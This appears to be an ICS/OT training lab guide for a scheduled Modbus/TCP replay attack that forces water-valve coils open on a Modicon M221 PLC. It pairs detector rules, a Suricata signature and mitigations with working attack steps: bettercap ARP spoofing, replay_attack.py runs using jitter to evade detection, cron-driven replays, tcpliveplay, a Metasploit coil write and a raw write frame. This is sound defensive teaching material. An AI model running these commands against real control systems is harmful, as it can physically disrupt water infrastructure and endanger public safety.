# Lab Guide — Scenario 11: Replay Attack on Water Transmission Valves

**Scripted / Scheduler Edition (repeatable, observable, safe)**

ICS/OT Security Training Lab — Instructor & Student Guide. For use only in an
isolated, authorized training environment. This edition drives the attack with a
small, maintained, config‑driven **replay script and scheduler** (this repo)
against **real hardware** (Modicon M221 PLC + physical HMI), with a laptop
**simulator** provided for rehearsal.

---

## 0. Scenario Summary (from exercise matrix)

| Field | Value |
|-------|-------|
| **# / Scenario** | 11 — Replay Attack on Water Transmission Valves |
| **Edition** | Scripted / Scheduler (this repo: `scenario-11-modbus-replay/`) |
| **Target Device** | Schneider Electric Modicon M221 PLC (physical) + physical HMI |
| **Tools** | `tshark` (capture), `replay_attack.py` + scheduler (replay), `replay_detector.py` / Zeek / Suricata (detect), ettercap/bettercap (visibility) |
| **Protocol** | Modbus/TCP, TCP 502 |
| **Attack Narrative** | Previously captured valve‑open commands are replayed repeatedly on a schedule. |
| **Impact** | Valves open unexpectedly; tank levels fluctuate abnormally; high/low alarms. |

**What this scenario teaches:** Modbus/TCP has **no message authentication and
no anti‑replay protection** (no sequence number, nonce, or timestamp an endpoint
validates). A recorded, legitimate valve‑open command can be re‑sent and the PLC
obeys it — the attacker never needs to craft the protocol, only capture and
resend. This edition turns the single captured write into the *"replayed
repeatedly"* behaviour using a scheduler, and makes both the attack and its
detection reproducible.

---

## 1. ⚠ The one technical gotcha — read first

Plain **`tcpreplay` does NOT work** for this attack. Modbus/TCP rides on TCP
(port 502). If you blast a captured pcap at the network, the M221's TCP stack
rejects it — the sequence numbers, ACKs and handshake don't match a real
session, so you get a RST and nothing happens. Many students burn an hour here.

The reliable method — and the one this repo automates — is an **application‑layer
replay**: read the valve‑open write out of the capture, then re‑issue the same
Modbus command over a **fresh, valid TCP session**, repeated on a schedule.

| Method | Tool (this edition) | How it works | Reliability |
|--------|--------------------|--------------|-------------|
| **Application‑layer replay (recommended)** | `replay_attack.py` | Re‑issues the decoded write over a fresh valid TCP session, once per scheduled tick. | ✅ High — the true "replay" of the command |
| Packet‑level TCP replay | `tcpliveplay` | Redoes the handshake and rewrites sequence numbers for one captured flow. | ⚠ Works, strict single‑flow requirements |

Start with the application‑layer method (the script). Use `tcpliveplay` only for
the "true packet replay" learning objective.

---

## 2. Tool Inventory

| Phase | Tool | Source | License |
|-------|------|--------|---------|
| Traffic visibility (MITM) | ettercap / bettercap | apt / github | GPL |
| Capture | Wireshark / tshark (Modbus dissector) | wireshark.org | GPL |
| Isolate / export flow | Wireshark "Follow TCP Stream" / `editcap` | wireshark.org | GPL |
| **App‑layer replay + scheduler** | **`replay_attack.py`** (this repo) | `scenario-11-modbus-replay/` | repo |
| App‑layer replay (alt) | `mbpoll` / Metasploit `scanner/scada/modbusclient` | apt / metasploit.com | GPLv3 / BSD |
| Packet‑level TCP replay | `tcpliveplay` (tcpreplay suite) | apt install tcpreplay | GPLv3/BSD |
| **Detection (repo)** | **`replay_detector.py`** (live tshark / pcap) | `scenario-11-modbus-replay/` | repo |
| Detection (production) | Zeek + ICSNPP‑Modbus; Suricata `modbus` keyword | zeek.org / suricata.io | BSD / GPL |
| Rehearsal (no hardware) | `plc_valve_sim.py`, `hmi_client.py`, `run_demo.sh` | `scenario-11-modbus-replay/` | repo |

The repo scripts require only the **Python 3.8+ standard library**. Live
detection additionally needs `tshark` (Wireshark) and capture privileges.

---

## 3. ⚠ Authorization & Safety

- Isolated lab VLAN and the lab M221 only. **Never** production/shared OT.
- Replayed valve commands **physically actuate valves**. Confirm the water rig /
  simulation is safe, and that repeatedly cycling a valve won't damage the bench.
- Record a baseline valve/tank state before starting; restore in cleanup
  (`replay_attack.py --restore`).
- If you use ARP spoofing (Section 5) to capture, it is disruptive — run only as
  the instructor directs.
- **Built‑in guard:** `replay_attack.py` refuses any non‑loopback target unless
  you pass `--i-am-authorized`, and prints the target before every run.

---

## 4. Lab Environment

```
                 [ Attacker VM (Kali) ]  192.168.10.100
                          |
        ------------------+------------------  OT VLAN 192.168.10.0/24
          |               |                |
   [ M221 PLC ]       [ VTScada / HMI ]  [ Eng. Laptop ]
   192.168.10.50      192.168.10.20      192.168.10.30
   (valve/tank logic) (issues legit       (setup)
    Modbus TCP :502     valve-open cmds)
```

### 4.1 Capture prerequisite — you must SEE the traffic

On a switched network the attacker won't see HMI→PLC Modbus by default. To
capture the legitimate valve‑open command you need visibility, via one of:

- **SPAN / mirror port** on the switch (cleanest for a lab — ties to Scenario 6), or
- **ARP spoofing** to MITM the HMI↔PLC path (ettercap/bettercap — ties to Scenario 1), or
- Attacker placed on a **tap/hub** segment by the instructor.

### 4.2 Instructor setup

- Configure the M221 valve logic (e.g. `%M5` = `Valve_Open` coil, `%MW40` =
  `Valve_Position` setpoint, `%MW30` = `Tank_Level` feedback with high/low alarms).
- During the exercise, issue a real valve‑open from the HMI so the attacker has
  legitimate traffic to capture.
- Give students the visibility method to use (mirror vs. ARP spoof).
- ⚠ **M221 address note:** `%M5` does **not** necessarily map to Modbus coil
  address 5 — the Modbus mapping is configured separately. Students must use the
  **address they observe on the wire**, not the `%M` number.

### 4.3 (Optional) Rehearse on a laptop first — no hardware

Before touching the PLC, run the whole chain against the bundled simulator:

```bash
cd scenario-11-modbus-replay
./run_demo.sh          # PLC sim + detector + one legit write + scheduled replay
```

You'll watch the tank climb to a **HIGH ALARM** while `[ALERT R1]`/`[ALERT R3]`
fire. Tune with `REPLAYS=12 INTERVAL=1 ./run_demo.sh`.

---

## 5. Phase 1 — Gain Visibility & Capture

**Goal:** capture a genuine valve‑open Modbus write.

**Option A — mirror port (preferred in lab):** just capture.

**Option B — ARP spoof for MITM (if instructed):**

```bash
# bettercap - put attacker between HMI (192.168.10.20) and PLC (192.168.10.50)
sudo bettercap -iface eth0
> set arp.spoof.targets 192.168.10.20,192.168.10.50
> arp.spoof on
> net.sniff on
```

Capture Modbus while the instructor triggers the valve‑open from the HMI:

```bash
sudo tshark -i eth0 -f "tcp port 502" -w valve_capture.pcap
```

---

## 6. Phase 2 — Identify & Isolate the Valve‑Open Command

Open `valve_capture.pcap` in Wireshark and find the write. Display filters:

- `modbus.func_code == 5` → Write Single Coil (e.g. `Valve_Open` = 1)
- `modbus.func_code == 6` → Write Single Register
- `modbus.func_code == 15` / `16` → Write Multiple Coils / Registers

Record the **unit ID, function code, reference address, and value written**
(e.g. FC05, coil address 5, value ON). These are what you'll replay.

You have three ways to hand that write to the scheduler (Section 7):

1. **Decoded values** — `--func coil --address <ADDR> --value on`
2. **Raw captured frame as hex** — `--frame 00000000000601050005ff00`
   (copy the Modbus bytes from Wireshark; the write PDU is replayed byte‑for‑byte,
   only the MBAP transaction id is re‑stamped per session)
3. **The pcap itself** — `--pcap valve_capture.pcap` (first Modbus write is
   extracted automatically; needs `scapy`)

For the packet‑level method (Section 7.2) export a single TCP flow: right‑click
the valve‑open packet → **Follow → TCP Stream**, then **File → Export Specified
Packets** (or `editcap`) to save just that one conversation as `valve_flow.pcap`.
`tcpliveplay` requires a pcap with **exactly one** TCP flow.

---

## 7. Phase 3 — Replay the Command (scripted + scheduled)

### 7.1 Application‑layer replay with the scheduler (recommended)

Re‑issue the decoded command over fresh valid sessions, on a schedule. This is
the functional replay and proves the missing anti‑replay/authentication.

**Single shot** (equivalent to one `mbpoll` write):

```bash
python3 replay_attack.py --target 192.168.10.50 --port 502 \
        --func coil --address <ADDR_FROM_CAPTURE> --value on \
        --once --i-am-authorized
```

**Replayed repeatedly** (the scenario's behaviour) — every 2 s, forcing the
valve open again and again, fighting operator attempts to close it:

```bash
python3 replay_attack.py --target 192.168.10.50 --port 502 \
        --func coil --address <ADDR_FROM_CAPTURE> --value on \
        --interval 2 --duration 30 --restore --i-am-authorized
```

Or replay the captured bytes directly instead of retyping the decode:

```bash
python3 replay_attack.py --target 192.168.10.50 --port 502 \
        --pcap valve_capture.pcap --interval 2 --count 15 --i-am-authorized
```

**Scheduler flags:** `--interval` (seconds between replays), `--jitter`
(±random seconds, to evade naïve fixed‑interval detection), `--count` (stop
after N), `--duration` (stop after N seconds), `--once` (single shot).
**Safety/util:** `--dry-run` (print frames, send nothing), `--restore` (command
the valve closed on exit), `--i-am-authorized` (required for non‑loopback),
`--timeout`.

> Each replay opens a **new** TCP session (fresh source port), exactly like a
> looped `mbpoll` / `tcpliveplay` — which is itself a detection signature
> (Section 10, rule R3).

### 7.2 Packet‑level TCP replay (`tcpliveplay`, alternative)

Replays the captured TCP flow by redoing the handshake and rewriting sequence
numbers against the live PLC:

```bash
# Syntax: tcpliveplay <device> <file.pcap> <dest IP> <dest MAC> <src port>
sudo tcpliveplay eth0 valve_flow.pcap 192.168.10.50 <PLC_MAC> random
```

`<PLC_MAC>` = the M221's MAC (`arp -n 192.168.10.50` after a ping). `random`
picks a source port in 49152–65535. `valve_flow.pcap` must contain only **one**
TCP flow (Section 6 export). Confirm argument order with `man tcpliveplay`.

### 7.3 Using an OS scheduler instead of the built‑in one

The built‑in scheduler is recommended (clean Ctrl+C, `--restore`, jitter). If the
exercise specifically calls for an OS scheduler, use `--once` per fire:

```bash
# cron — replay once a minute
* * * * * cd /path/to/scenario-11-modbus-replay && \
  python3 replay_attack.py --once --func coil --address <ADDR> --value on \
  --target 192.168.10.50 --port 502 --i-am-authorized

# systemd timer — a --once ExecStart on an OnUnitActiveSec=2s timer
# watch — watch -n2 'python3 replay_attack.py --once ...'
```

### 7.4 Metasploit alternative (app‑layer)

```
msfconsole -q
msf6 > use auxiliary/scanner/scada/modbusclient
msf6 > set RHOSTS 192.168.10.50
msf6 > set UNIT_NUMBER 1
msf6 > set ACTION WRITE_COIL
msf6 > set DATA_ADDRESS <ADDR>
msf6 > set DATA 1
msf6 > run          # re-run to replay repeatedly
```

---

## 8. Phase 4 — Observe Impact

On the HMI / VTScada mimic and the water rig, document + screenshot:

- Valve opens unexpectedly with **no operator command logged**.
- Operator closes it → the replay re‑opens it → valve state **oscillates**.
- Tank level fluctuates abnormally (fill/drain cycling) → **high/low alarms**.
- Note the mismatch between the operator audit trail and actual valve state.

*(In rehearsal, `plc_valve_sim.py` prints the tank level and fires
`*** HIGH ALARM ***` so students see the same effect without the rig.)*

---

## 9. Cleanup / Restore

```bash
# The scheduler restores automatically on exit if you passed --restore.
# To close the valve manually and return to baseline:
python3 replay_attack.py --target 192.168.10.50 --port 502 \
        --func coil --address <ADDR> --value off --once --i-am-authorized

# Or with mbpoll:
#   mbpoll -m tcp -a 1 -0 -t 0 -r <ADDR> 192.168.10.50 0

# If ARP spoofing was used, stop it:
#   bettercap> arp.spoof off
```

Verify valve/tank return to baseline, alarms clear, ARP tables are clean
(`arp -n` on HMI/PLC), and the instructor confirms a safe idle state.

---

## 10. Detection (Blue Team)

Replay has recognizable fingerprints. `replay_detector.py` implements them as
live rules; Zeek/Suricata are the production equivalents.

### 10.1 Repo detector (`replay_detector.py`)

Live from the wire on real hardware (mirror/SPAN port), or from a pcap:

```bash
# live
sudo python3 replay_detector.py --iface eth0 \
        --hmi-ip 192.168.10.20 --plc-ip 192.168.10.50 --valve-coil <ADDR>

# offline
python3 replay_detector.py --pcap valve_capture.pcap \
        --hmi-ip 192.168.10.20 --valve-coil <ADDR>
```

It decodes the raw `tcp.payload` (so it's independent of Wireshark's per‑version
Modbus field names) and raises:

- **R1 — repeated identical writes.** Same `(source, unit, func, address, value)`
  ≥ `--count` times within `--window` seconds (default 3 in 10 s — the Suricata
  rule below).
- **R2 — non‑HMI writer.** A valve‑coil write from a source IP that is not the
  known HMI (`--hmi-ip`). On real hardware attacker ≠ HMI, so this fires.
- **R3 — source‑port churn.** Many fresh source ports to the PLC in the window —
  the signature of a looped/scheduled replay opening new sessions.

### 10.2 Wireshark / tshark

```bash
sudo tshark -i eth0 -f "tcp port 502" -w detect.pcap
```

Look for: repeated identical writes (same FC/addr/value) at a steady interval;
writes to the valve coil from a source IP that is **not** the HMI; new TCP source
ports opening repeatedly to `:502`.

### 10.3 Zeek + ICSNPP‑Modbus

`modbus.log` shows function, address, value, source. Alert on write function
codes (5/6/15/16) from a non‑master host, and/or a burst of identical
valve‑coil writes (replay signature).

### 10.4 Suricata

```
alert modbus any any -> $PLC 502 (msg:"Repeated Modbus valve write - possible replay"; \
    modbus: function 5; threshold: type both, track by_src, count 3, seconds 10; sid:1000011;)
```

### 10.5 Detect the enabling MITM (if ARP spoof used)

`arpwatch` or Zeek alerts on an IP↔MAC binding change (HMI/PLC MAC flip).

**Detection deliverable:** a pcap or detector/Zeek/Suricata log showing the
repeated valve‑open writes, the source IP, and the timing pattern.

---

## 11. Mitigations

| Control | Effect on this scenario |
|---------|------------------------|
| Network segmentation / zones & conduits | Attacker can't reach the HMI↔PLC path to capture or replay. |
| Prevent MITM — Dynamic ARP Inspection, DHCP snooping, static ARP, port security | Blocks the ARP‑spoof capture step. |
| Firewall / ACL on 502 | Only the authorized master may open Modbus to the PLC; replay from another host is dropped. |
| Modbus/TCP Security (TLS) or transport encryption / VPN | Adds authentication + integrity + session freshness Modbus lacks — a replayed old session fails. |
| M221 write protection / access control (EcoStruxure Machine Expert Basic) | Restricts unauthorized writes. |
| Continuous monitoring with rate/duplication logic (`replay_detector.py` / Zeek / Suricata) | Detects the repeated identical writes that define replay. |

**Teaching point:** classic Modbus/TCP has no built‑in anti‑replay — there is no
sequence/nonce/timestamp an endpoint validates. Mitigation is therefore mostly
network‑layer (segmentation, anti‑MITM, ACLs) plus detection, unless you can
adopt Modbus/TCP Security (TLS).

---

## 12. Student Deliverables

1. The capture `valve_capture.pcap` and the decoded command (FC/address/value).
2. Evidence of replay: the `replay_attack.py` command used (with scheduler flags)
   and its run output.
3. HMI/mimic screenshots of valve oscillation + tank fluctuation/alarms.
4. Detection artifact: `replay_detector.py` alert output (R1/R2/R3) or a
   Zeek/Suricata log showing the repetition pattern.
5. Write‑up: why Modbus is replay‑able, and the top‑3 mitigations.

---

## 13. References

- Modbus Organization — Modbus Application Protocol & Modbus/TCP spec; Modbus/TCP Security (TLS) spec.
- This repo — `scenario-11-modbus-replay/README.md` (tool reference, rehearsal rig).
- Tcpreplay / tcpliveplay — tcpreplay.appneta.com/wiki/tcpliveplay.
- mbpoll — github.com/epsilonrt/mbpoll.
- Wireshark — Modbus dissector; `modbus.func_code`; Follow TCP Stream / Export Specified Packets.
- bettercap / ettercap — MITM / ARP spoofing for capture visibility.
- Metasploit — `auxiliary/scanner/scada/modbusclient`.
- CISA ICSNPP — github.com/cisagov/icsnpp-modbus (Zeek Modbus parser).
- Suricata — `modbus` keyword; `threshold` / `detection_filter`.
- MITRE ATT&CK for ICS — T0855 Unauthorized Command Message, T0831 Manipulation of Control, T0842 Network Sniffing, T0830 Adversary‑in‑the‑Middle.
- IEC 62443 — zones & conduits, segmentation, anti‑MITM controls.
- Schneider Electric — Modicon M221 / EcoStruxure Machine Expert Basic programming guide.

---

*Scripted / Scheduler edition of the open‑source‑toolchain lab guide for
authorized ICS/OT security training. Isolated lab use only.*
